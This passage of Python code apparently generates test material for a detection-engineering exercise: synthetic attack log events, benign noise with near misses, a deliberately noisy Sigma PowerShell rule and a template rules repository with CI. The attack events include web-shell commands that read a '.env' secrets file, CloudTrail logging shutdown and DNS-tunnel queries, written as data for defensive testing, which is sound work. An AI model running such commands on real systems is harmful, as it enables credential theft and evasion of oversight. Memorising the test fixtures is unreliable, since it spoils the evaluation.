        "log-cleared": [{"_category": "security", "EventID": 1102, "SubjectUserName": u, "Computer": c} for u, c in (("svc-backup2", "LOS-FS01"), ("administrator", "ACC-DC01"), ("j.doe", "NBO-FS01"))],
        "ssh-bruteforce-success": [{"_category": "linux_auth", "program": "sshd", "message": f"Accepted password for {u} from 203.0.113.77 port 40212 ssh2",
                                    "user": u, "src_ip": "203.0.113.77", "auth_method": "password", "host": "nbo-portal01"} for u in ("deploy", "ubuntu", "git")],
        "web-shell-commands": [{"_category": "webserver", "c-ip": "198.51.100.140", "cs-method": "GET", "cs-uri-stem": "/uploads/invoice-scan.php",
                                "cs-uri-query": f"c={q}", "sc-status": 200} for q in ("id", "uname%20-a", "cat%20/var/www/.env")],
        "cloudtrail-stoplogging": [{"_category": "cloudtrail", "eventSource": "cloudtrail.amazonaws.com", "eventName": n,
                                    "userIdentity.userName": u, "sourceIPAddress": "203.0.113.201"} for n, u in (("StopLogging", "build-legacy"), ("DeleteTrail", "build-legacy"), ("StopLogging", "ops-temp"))],
        "dns-tunnel-queries": [{"_category": "dns", "QueryName": f"{lab}.t1.datalink-sync.example", "QueryType": "TXT", "Computer": "NBO-ACC-02"}
                               for lab in ("mzxw6ytboi2dsnrsgq3tqobqgeztqnjxha4tqnrv", "nbswy3dpeb3w64tmmqqgc3dfmzxw6ytboi2dsnrs", "gezdgnbvgy3tqojqgezdgnbvgy3tqojqgezdgnbv")],
    }
    return sets


def s3_benign(n=None):
    """Two weeks of benign events across categories, including the near misses and the noisy-rule groups."""
    rng = random.Random(20270615)
    base = datetime(2027, 6, 15, tzinfo=UTC)
    out = []
    days = 14
    hosts = [f"{o}-{k}-{i:02d}" for o in ("ACC", "LOS", "NBO", "FNA") for k in ("FIN", "OPS", "HR") for i in range(1, 6)]
    apps = [r"C:\Program Files\Google\Chrome\Application\chrome.exe", r"C:\Windows\System32\svchost.exe", EXCEL, WORD,
            r"C:\Windows\explorer.exe", r"C:\Program Files\Microsoft OneDrive\OneDrive.exe"]
    for d in range(days):
        day = base + timedelta(days=d)
        for _ in range(310):  # IT deploy agent (signed, fixed path)
            t = day + timedelta(seconds=rng.uniform(0, 86400))
            out.append(_proc(t, rng.choice(hosts), "KFL\\svc-deploy", PS,
                             r'powershell.exe -nop -w hidden -File "C:\Program Files\KFL\deploy\agent.ps1" -Invoke-Deploy',
                             r"C:\Program Files\KFL\deploy\agent.exe", {"Signer": "KFL Code Signing"}))
        for _ in range(60):  # server monitoring script
            t = day + timedelta(seconds=rng.uniform(0, 86400))
            out.append(_proc(t, rng.choice(["NBO-SRV-APP", "LOS-FS01", "ACC-FS01"]), "NT AUTHORITY\\SYSTEM", PS,
                             r'powershell.exe -nop -File "C:\ProgramData\KFLMon\check.ps1" -Invoke-Check', r"C:\Windows\System32\svchost.exe"))
        for _ in range(25):  # SOC jump host analysts
            t = day + timedelta(seconds=rng.uniform(0, 86400))
            out.append(_proc(t, "NBO-SOC-JUMP01", "KFL\\w.kamau", PS, "powershell.exe -nop -c Invoke-Command -ComputerName LOS-FS01 { Get-WinEvent -MaxEvents 50 }", r"C:\Windows\explorer.exe"))
        for _ in range(5):  # misc admin
            t = day + timedelta(seconds=rng.uniform(0, 86400))
            out.append(_proc(t, rng.choice(hosts), "KFL\\it-admin", PS, "powershell.exe -c Invoke-WebRequest https://portal.kfl.example/health", r"C:\Windows\explorer.exe"))
        for _ in range(2):  # near miss: Excel opens another Excel / a signed IT macro calls a script by -File
            t = day + timedelta(seconds=rng.uniform(0, 86400))
            out.append(_proc(t, rng.choice(hosts), "KFL\\user", CMD, r'cmd.exe /c "C:\Program Files\KFL\addins\print.bat"', EXCEL))
        for _ in range(4500):
            t = day + timedelta(seconds=rng.uniform(0, 86400))
            cat = rng.random()
            if cat < 0.45:
                img = rng.choice(apps)
                out.append(_proc(t, rng.choice(hosts), "KFL\\user", img, f'"{img}"', r"C:\Windows\explorer.exe"))
            elif cat < 0.75:
                ok = rng.random() < 0.95
                e = {"_category": "security", "EventID": 4624 if ok else 4625, "LogonType": rng.choice([2, 3, 3, 10]), "TargetUserName": rng.choice(USERS),
                     "IpAddress": rng.choice(CLIENTS), "Computer": rng.choice(["LOS-DC01", "FNA-DC01"])}
                if not ok:
                    e["SubStatus"] = "0xC000006A"
                out.append(e)
            elif cat < 0.85:
                out.append({"_category": "dns", "QueryName": rng.choice(["outlook.office365.com", "teams.microsoft.com", "www.google.com",
                                                                         "a1b2c3d4e5f6.cdn.cloudflare.com", "portal.kfl.example"]),
                            "QueryType": rng.choice(["A", "AAAA", "A", "TXT" if rng.random() < 0.02 else "A"]), "Computer": rng.choice(hosts)})
            elif cat < 0.93:
                out.append({"_category": "webserver", "c-ip": f"192.0.2.{rng.randint(2, 250)}", "cs-method": "GET",
                            "cs-uri-stem": rng.choice(["/", "/track", "/account", "/uploads/photo_2041.jpg"]), "cs-uri-query": "-", "sc-status": 200})
            elif cat < 0.97:
                out.append({"_category": "linux_auth", "program": "sshd", "message": "Accepted publickey for wanjiru from 192.0.2.10 port 50111 ssh2",
                            "user": "wanjiru", "src_ip": "192.0.2.10", "auth_method": "publickey", "host": "nbo-portal01"})
            else:
                out.append({"_category": "cloudtrail", "eventSource": rng.choice(["s3.amazonaws.com", "sts.amazonaws.com"]),
                            "eventName": rng.choice(["GetObject", "AssumeRole", "PutObject"]), "userIdentity.userName": "kfl-ci-deploy", "sourceIPAddress": "192.0.2.20"})
        # near misses outside process events
        out.append({"_category": "security", "EventID": 4732, "TargetUserName": "Administrators", "MemberName": f"KFL\\newstarter{d}",
                    "SubjectUserName": "svc-provision", "Computer": rng.choice(hosts)})
        if d == 9:
            out.append({"_category": "cloudtrail", "eventSource": "cloudtrail.amazonaws.com", "eventName": "StopLogging",
                        "userIdentity.userName": "trail-migration", "sourceIPAddress": "192.0.2.20", "change": "CHG-1101"})
    return out if n is None else out[:n]


NOISY_RULE = """title: Suspicious PowerShell (deliberately noisy, tune me)
id: 4d2b1a9e-6c3f-4f0e-9b8a-1c2d3e4f5a6b
status: experimental
description: Flags PowerShell with flags or functions often used by attackers. Far too broad as written.
author: KFL SOC
date: 2027-07-01
tags:
  - attack.execution
  - attack.t1059.001
logsource:
  product: windows
  category: process_creation
detection:
  selection_image:
    Image|endswith: '\\powershell.exe'
  selection_flags:
    CommandLine|contains:
      - '-enc'
      - '-nop'
      - 'Invoke-'
      - 'DownloadString'
      - '-w hidden'
  condition: selection_image and selection_flags
falsepositives:
  - Administrative scripts
level: medium
"""

TEMPLATE_REPO = {
    "README.md": "# KFL detections\n\nSigma rules for the KFL SOC with tests and runbooks.\n\n- `rules/<tactic>/<rule>.yml`: Sigma rules\n- `tests/<rule>/positive.jsonl`, `negative.jsonl`: test events\n- `docs/<rule>.md`: alert runbooks\n\nRun all tests: `python tools/lil-check.pyz sigma-test --all .`\n",
    "CHANGELOG.md": "# Changelog\n\n## Unreleased\n",
    "rules/.gitkeep": "", "tests/.gitkeep": "",
    "docs/runbook-template.md": "# <Rule title>\n\nRule id:\nATT&CK:\nOwner:\nLast tested:\n\n## What this alert means\n\n## Why it matters\n\n## Data used\n\n## Triage steps\n1.\n\n## True positive looks like\n\n## False positive looks like\n\n## Response and escalation\n\n## Known false positives and filters\n",
    ".github/workflows/ci.yml": """name: detections
on: [push, pull_request]
jobs:
  test:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
      - uses: actions/setup-python@6d4fd22b20465ccc0f7354476588e8df7c9ca0e0 # v7.1.0
        with:
          python-version: "3.12"
      - run: pip install sigma-cli==4.2.0
      - run: sigma check rules/
      - run: python tools/lil-check.pyz sigma-test --all .
      - name: Every rule has tests and a runbook; ids are unique
        run: |
          python - <<'PY'
          import pathlib, re, sys
          ids, bad = set(), []
          for r in pathlib.Path("rules").rglob("*.yml"):
              t = r.read_text()
              m = re.search(r"^id:\\s*(\\S+)", t, re.M)
              if not m or m.group(1) in ids: bad.append(f"{r}: missing or duplicate id")
              else: ids.add(m.group(1))
              for need in (pathlib.Path("tests", r.stem, "positive.jsonl"), pathlib.Path("tests", r.stem, "negative.jsonl"), pathlib.Path("docs", r.stem + ".md")):
                  if not need.exists(): bad.append(f"{r}: missing {need}")
          print("\\n".join(bad) or "complete"); sys.exit(1 if bad else 0)
          PY
""",
}
